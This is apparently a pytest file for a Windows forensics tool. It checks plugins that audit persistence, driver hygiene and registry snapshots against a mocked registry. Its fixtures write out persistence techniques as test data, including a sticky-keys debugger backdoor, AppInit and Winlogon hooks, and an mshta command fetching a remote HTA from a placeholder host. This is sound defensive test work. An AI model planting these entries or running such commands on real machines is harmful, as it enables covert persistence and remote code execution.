"""persistence_audit, driver_hygiene and snapshot against the replies the real
client gives: one typed ``value`` per registry entry, and full paths in
directory listings. All three used to read fields that are not there, so they
found nothing and said so with confidence.
"""
from __future__ import annotations

import importlib.util
from pathlib import Path
from types import SimpleNamespace

import pytest

from pry.sdk.winpath import command_program, full_path, is_under, reg_value

_PLUGINS = Path(__file__).resolve().parents[2] / "plugins"
_SVC = r"SYSTEM\CurrentControlSet\Services"
_NT = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion"
_RUN = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
_DRIVERS = r"C:\Windows\System32\drivers"


def _load(name: str):
    spec = importlib.util.spec_from_file_location(
        f"plugin_{name}", _PLUGINS / name / "run.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class Client:
    """Registry and files with the shapes ``AgentClient`` returns."""

    def __init__(self, registry: dict, folders: dict[str, list[str]] | None = None,
                 deny: str = "") -> None:
        self.registry = registry        # {(hive, key): {value: data}}
        self.folders = {k.lower(): v for k, v in (folders or {}).items()}
        self.deny = deny

    def _check(self, key: str) -> None:
        if self.deny and self.deny in key:
            raise RuntimeError("RegOpenKeyExW gle=5 Access is denied.")

    async def reg_enum(self, hive, subkey, *, want_subkeys, want_values):
        self._check(subkey)
        prefix = subkey + "\\"
        subs = [k[len(prefix):] for h, k in self.registry
                if h == hive and k.startswith(prefix)]
        if (hive, subkey) not in self.registry and not subs:
            raise RuntimeError("RegOpenKeyExW gle=2 The system cannot find "
                               "the file specified.")
        return {"subkeys": subs, "values": [
            {"name": n} for n in self.registry.get((hive, subkey), {})]}

    async def reg_get(self, hive, subkey, value):
        self._check(subkey)
        data = self.registry.get((hive, subkey), {}).get(value)
        if data is None:
            raise RuntimeError("RegQueryValueExW gle=2 The system cannot find "
                               "the file specified.")
        if isinstance(data, bytes):
            return {"type": 3, "size": len(data), "hex": data.hex()}
        kind = 4 if isinstance(data, int) else 7 if isinstance(data, list) else 2
        return {"type": kind, "size": 4, "value": data}

    async def file_list_dir(self, path, recursive=False, max_entries=2000):
        if path.lower() not in self.folders:
            raise RuntimeError("path not found")
        return [{"name": f"{path}\\{n}", "dir": False, "size": 10}
                for n in self.folders[path.lower()]]

    async def status(self):
        return {}


def _sdk(client, tmp_path, modules=()):
    filed: list[tuple] = []

    async def mods(**_kw):
        return [{"name": m, "path": f"\\SystemRoot\\System32\\drivers\\{m}"}
                for m in modules]

    return SimpleNamespace(
        mem=SimpleNamespace(view=lambda _n: SimpleNamespace(client=client)),
        mods=SimpleNamespace(list=mods), artifacts_dir=str(tmp_path),
        findings=SimpleNamespace(
            record=lambda sev, title, desc, refs="": filed.append((sev, title)) or 1,
            evidence=lambda *a: None),
        filed=filed)


def _service(name: str, path: str | None, *, start=2, kind=1) -> dict:
    values = {"Start": start, "Type": kind}
    if path is not None:
        values["ImagePath"] = path
    return {("HKLM", f"{_SVC}\\{name}"): values}


# ---------------------------------------------------------------- helpers ----

@pytest.mark.parametrize("raw, want", [
    (r"\SystemRoot\System32\drivers\a.sys", r"C:\Windows\System32\drivers\a.sys"),
    (r"\??\C:\x\a.sys", r"C:\x\a.sys"),
    (r"system32\DRIVERS\a.sys", r"C:\Windows\system32\DRIVERS\a.sys"),
    (r"%SystemRoot%\a.exe", r"C:\Windows\a.exe"),
    (r"%ProgramFiles(x86)%\a.exe", r"C:\Program Files (x86)\a.exe"),
    ("explorer.exe", "explorer.exe"), ("", ""), (None, ""),
])
def test_full_path(raw, want):
    assert full_path(raw) == want


@pytest.mark.parametrize("command, want", [
    (r'"C:\Program Files\A B\x.exe" -flag', r"C:\Program Files\A B\x.exe"),
    (r"C:\Program Files\A B\x.exe -flag", r"C:\Program Files\A B\x.exe"),
    (r"%windir%\system32\svchost.exe -k netsvcs", r"C:\Windows\system32\svchost.exe"),
    ("", ""),
])
def test_command_program(command, want):
    assert command_program(command) == want


def test_is_under_cannot_be_fooled_by_dots_or_lookalikes():
    folders = [r"c:\windows\system32"]
    assert is_under(r"C:\WINDOWS\System32\drivers\a.sys", folders)
    assert not is_under(r"C:\Windows\System32\..\Temp\a.exe", folders)
    assert not is_under(r"C:\Windows\System32evil\a.exe", folders)
    assert not is_under("", folders)


def test_reg_value_reads_both_reply_shapes():
    assert reg_value({"type": 4, "value": 0}) == 0      # 0 is data, not "empty"
    assert reg_value({"type": 3, "hex": "00ff"}) == "00ff"
    raw = {"hex": "03000000", "str": "s", "qword": 3, "multi_sz": ["m"]}
    assert [reg_value({"type": t, **raw}) for t in (4, 2, 7, 3)] == [
        3, "s", ["m"], "03000000"]


# ------------------------------------------------------ persistence_audit ----

def _clean_windows() -> dict:
    """What an untouched Windows 11 has in the audited places."""
    return {
        **_service("Dhcp", r"%SystemRoot%\system32\svchost.exe -k LocalService", kind=0x20),
        **_service("disk", r"System32\drivers\disk.sys", start=0),
        **_service("Beep", None, start=1),
        ("HKLM", f"{_NT}\\Winlogon"): {
            "Shell": "explorer.exe", "Userinit": r"C:\Windows\system32\userinit.exe,"},
        ("HKLM", f"{_NT}\\Windows"): {
            "AppInit_DLLs": "", "LoadAppInit_DLLs": 0, "RequireSignedAppInit_DLLs": 1},
        ("HKLM", f"{_NT}\\Image File Execution Options\\a.exe"): {"GlobalFlag": 1},
    }


async def _audit(registry, tmp_path, **kw):
    sdk = _sdk(Client(registry, **kw), tmp_path)
    return await _load("persistence_audit").run(sdk, {}), sdk.filed


async def test_audit_is_quiet_on_a_clean_windows(tmp_path):
    out, filed = await _audit(_clean_windows(), tmp_path)
    assert filed == [] and out["severity"] == "info" and out["status"] == "scanned"
    assert out["counts"]["canonical_suppressed"] == 5


async def test_audit_reports_every_category(tmp_path):
    reg = _clean_windows() | {
        **_service("evil", r"\??\C:\Users\Public\evil.sys", start=1),
        ("HKLM", _RUN): {"up": r'"C:\Users\x\up.exe" /q'},
        ("HKLM", f"{_NT}\\Image File Execution Options\\sethc.exe"): {
            # Windows' own cmd.exe: the sticky-keys backdoor
            "Debugger": r"C:\Windows\System32\cmd.exe"},
    }
    reg["HKLM", f"{_NT}\\Winlogon"]["Userinit"] += r"C:\t\second.exe"
    reg["HKLM", f"{_NT}\\Windows"].update(AppInit_DLLs=r"C:\t\hook.dll")
    out, filed = await _audit(reg, tmp_path)
    assert {(f["category"], f["target"]) for f in out["filed"]} == {
        ("services", r"C:\Users\Public\evil.sys"),
        ("run_keys", r"C:\Users\x\up.exe"),
        ("winlogon", r"C:\t\second.exe"),
        ("ifeo", r"C:\Windows\System32\cmd.exe"),
        ("appinit", None)}
    assert out["counts"]["high"] == 1 and out["severity"] == "warning"


async def test_audit_says_when_it_could_not_look(tmp_path):
    out, _ = await _audit(_clean_windows(), tmp_path, deny=_SVC)
    assert out["ok"] is False and out["status"] == "failed"
    assert "no service could be read" in out["summary"]
    out, _ = await _audit(_clean_windows(), tmp_path, deny="Winlogon")
    assert out["ok"] is True and out["status"] == "partial"
    assert out["severity"] == "warning" and "Winlogon" in out["unread"][0]["key"]


@pytest.mark.parametrize("command", [
    r"C:\Windows\System32\rundll32.exe C:\Users\Public\evil.dll,Start",
    r"%windir%\system32\cmd.exe /c C:\Users\Public\e.exe",
    r'"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -File C:\e.ps1',
    r"C:\Windows\System32\mshta.exe http://x.test/a.hta",
])
async def test_audit_looks_past_launchers(tmp_path, command):
    reg = _clean_windows() | _service("svc", command, kind=0x10) | {
        ("HKLM", _RUN): {"r": command,
                         "ok": r"%windir%\system32\SecurityHealthSystray.exe",
                         "bare": r"%SystemRoot%\System32\cmd.exe",
                         "quoted": r'"C:\Windows\System32\cmd.exe"'}}
    out, _ = await _audit(reg, tmp_path)
    assert [(f["category"], f["target"]) for f in out["filed"]] == [
        ("run_keys", command), ("services", command)]


@pytest.mark.parametrize("value, data", [
    ("Shell", r"explorer.exe C:\t\evil.exe"),
    ("Userinit", r"C:\Windows\system32\userinit.exe C:\t\evil.exe"),
])
async def test_audit_reads_winlogon_arguments(tmp_path, value, data):
    reg = _clean_windows()
    reg["HKLM", f"{_NT}\\Winlogon"][value] = data
    out, _ = await _audit(reg, tmp_path)
    assert [f["target"] for f in out["filed"]] == [data]


# --------------------------------------------------------- driver_hygiene ----

async def test_hygiene_finds_each_anomaly_and_nothing_else(tmp_path):
    store = r"C:\Windows\System32\DriverStore\FileRepository\gpu"
    reg = {
        **_service("disk", r"System32\drivers\disk.sys", start=0),
        **_service("Beep", None, start=1),
        **_service("gpu", store.replace("C:\\Windows", "\\SystemRoot") + "\\gpu.sys", start=3),
        **_service("gone", r"System32\drivers\gone.sys", start=3),
        **_service("tool", r"\??\C:\tools\tool.sys", start=2),
        **_service("tool2", r"\??\C:\Tools\tool.sys", start=3),
        **_service("usermode", r"C:\x.exe", kind=0x10),
    }
    client = Client(reg, {_DRIVERS: ["disk.sys", "beep.sys", "unused.sys"],
                          store: ["gpu.sys"], r"C:\tools": ["tool.sys"]})
    sdk = _sdk(client, tmp_path, modules=["disk.sys", "Beep.SYS"])
    out = await _load("driver_hygiene").run(sdk, {})
    found = {(h.get("service") or h["path"], tuple(h["anomalies"])) for h in out["filed"]}
    assert found == {("gone", ("orphan",)),
                     ("tool", ("phantom", "uncanonical")),
                     (r"C:\tools\tool.sys", ("duplicate",))}
    assert out["counts"]["leftover"] == 0       # unused.sys is Windows' own
    assert out["totals"]["disk_sys_files"] == 3
    assert out["totals"]["services_scanned"] == 6


@pytest.mark.parametrize("client", [
    Client({}, {_DRIVERS: ["a.sys"]}),
    Client(_service("a", "a.sys"), {_DRIVERS: ["a.sys"]}, deny=_SVC),
], ids=["no-services", "denied"])
async def test_hygiene_fails_without_services(tmp_path, client):
    out = await _load("driver_hygiene").run(_sdk(client, tmp_path), {})
    assert out["ok"] is False and out["status"] == "failed"
    assert "nothing was checked" in out["summary"]


async def test_hygiene_is_quiet_about_what_every_windows_has(tmp_path):
    store = r"C:\Windows\System32\DriverStore\FileRepository\uiomap"
    reg = {**_service("Tcpip", r"System32\drivers\tcpip.sys", start=0),
           **_service("Tcpip6", r"System32\drivers\tcpip.sys", start=3),
           **_service("uiomap", store + r"\uiomap.sys", start=2)}
    client = Client(reg, {_DRIVERS: ["tcpip.sys"], store: ["uiomap.sys"]})
    out = await _load("driver_hygiene").run(
        _sdk(client, tmp_path, modules=["tcpip.sys"]), {})
    assert out["filed"] == [] and out["severity"] == "info"


@pytest.mark.parametrize("deny, folders", [
    ("", {}), ("ImagePath", {_DRIVERS: ["a.sys"]}), ("Type", {_DRIVERS: ["a.sys"]})])
async def test_hygiene_says_what_it_could_not_read(tmp_path, deny, folders):
    class Partly(Client):
        async def reg_get(self, hive, subkey, value):
            if value == deny and subkey.endswith("evil"):
                raise RuntimeError("RegQueryValueExW gle=5 Access is denied.")
            return await super().reg_get(hive, subkey, value)

    reg = _service("a", None) | _service("evil", r"\??\C:\t\evil.sys", start=3)
    out = await _load("driver_hygiene").run(
        _sdk(Partly(reg, folders), tmp_path, modules=["a.sys"]), {})
    assert out["status"] == "partial" and out["severity"] == "warning"
    assert out["unread"] and "could not be read" in out["summary"]


# ------------------------------------------------------ driver_candidates ----

async def test_candidates_without_services_accuse_nobody(tmp_path):
    client = Client(_service("a", None), {_DRIVERS: ["a.sys", "b.sys"]}, deny=_SVC)
    out = await _load("driver_candidates").run(_sdk(client, tmp_path), {})
    assert out["coverage"]["services"]["status"] == "unknown"
    assert out["severity"] == "warning" and "services" in out["summary"]
    assert not [c for c in out["candidates"] if "unregistered_on_disk" in c["flags"]]


async def test_candidates_know_the_default_driver_path(tmp_path):
    client = Client(_service("beep", None), {_DRIVERS: ["beep.sys", "odd.sys"]})
    out = await _load("driver_candidates").run(_sdk(client, tmp_path), {})
    assert [c["name"] for c in out["candidates"]
            if "unregistered_on_disk" in c["flags"]] == ["odd.sys"]
    assert out["coverage"]["services"]["status"] == "complete"


# --------------------------------------------------------------- snapshot ----

async def _snap(client, tmp_path, label):
    return await _load("snapshot").run(_sdk(client, tmp_path), {
        "mode": "capture", "label": label, "categories": ["services", "run_keys"]})


async def _compare(tmp_path):
    return await _load("snapshot").run(_sdk(Client({}), tmp_path), {
        "mode": "diff", "label": "a", "compare_to": "b"})


async def test_snapshot_sees_changed_registry_data(tmp_path):
    reg = _service("s", r"C:\good.sys") | {("HKLM", _RUN): {"r": "good.exe"}}
    await _snap(Client(reg), tmp_path, "a")
    await _snap(Client(reg), tmp_path, "b")
    assert (await _compare(tmp_path))["totals"] == {
        "added": 0, "removed": 0, "changed": 0}
    changed = _service("s", r"C:\evil.sys") | {("HKLM", _RUN): {"r": "evil.exe"}}
    await _snap(Client(changed), tmp_path, "b")
    out = await _compare(tmp_path)
    assert out["totals"]["changed"] == 2 and out["skipped"] == {}
    after = out["diff"]["services"]["changed"][0]["after"]
    assert after["imagepath"] == r"C:\evil.sys" and after["start"] == 2


async def test_snapshot_tells_missing_from_unreadable_run_keys(tmp_path):
    svc = _service("s", "a.sys")
    await _snap(Client(svc), tmp_path, "a")         # the key does not exist
    await _snap(Client(svc | {("HKLM", _RUN): {"r": "x"}}), tmp_path, "b")
    assert (await _compare(tmp_path))["totals"]["changed"] == 1
    out = await _snap(Client(svc, deny=_RUN), tmp_path, "b")
    assert out["severity"] == "warning" and f"HKLM\\{_RUN}" in out["errors"]
    out = await _compare(tmp_path)
    assert out["totals"]["changed"] == 0 and f"HKLM\\{_RUN}" in out["skipped"]


async def test_snapshot_does_not_compare_what_was_never_read(tmp_path):
    reg = _service("s", "a.sys") | {("HKLM", _RUN): {"r": "x"}}
    await _snap(Client(reg), tmp_path, "a")
    out = await _snap(Client(reg, deny=_SVC), tmp_path, "b")
    assert out["severity"] == "warning" and "services" in out["errors"]
    out = await _compare(tmp_path)
    assert out["totals"]["removed"] == 0 and out["severity"] == "warning"
    assert "could not be read" in out["skipped"]["services"]

    # files written before registry values were stored
    latest = tmp_path / "snapshots" / "a_latest.json"
    latest.write_text(latest.read_text().replace(
        '"schema_version": 2', '"schema_version": 1'))
    assert set((await _compare(tmp_path))["skipped"]) == {"services", "run_keys"}
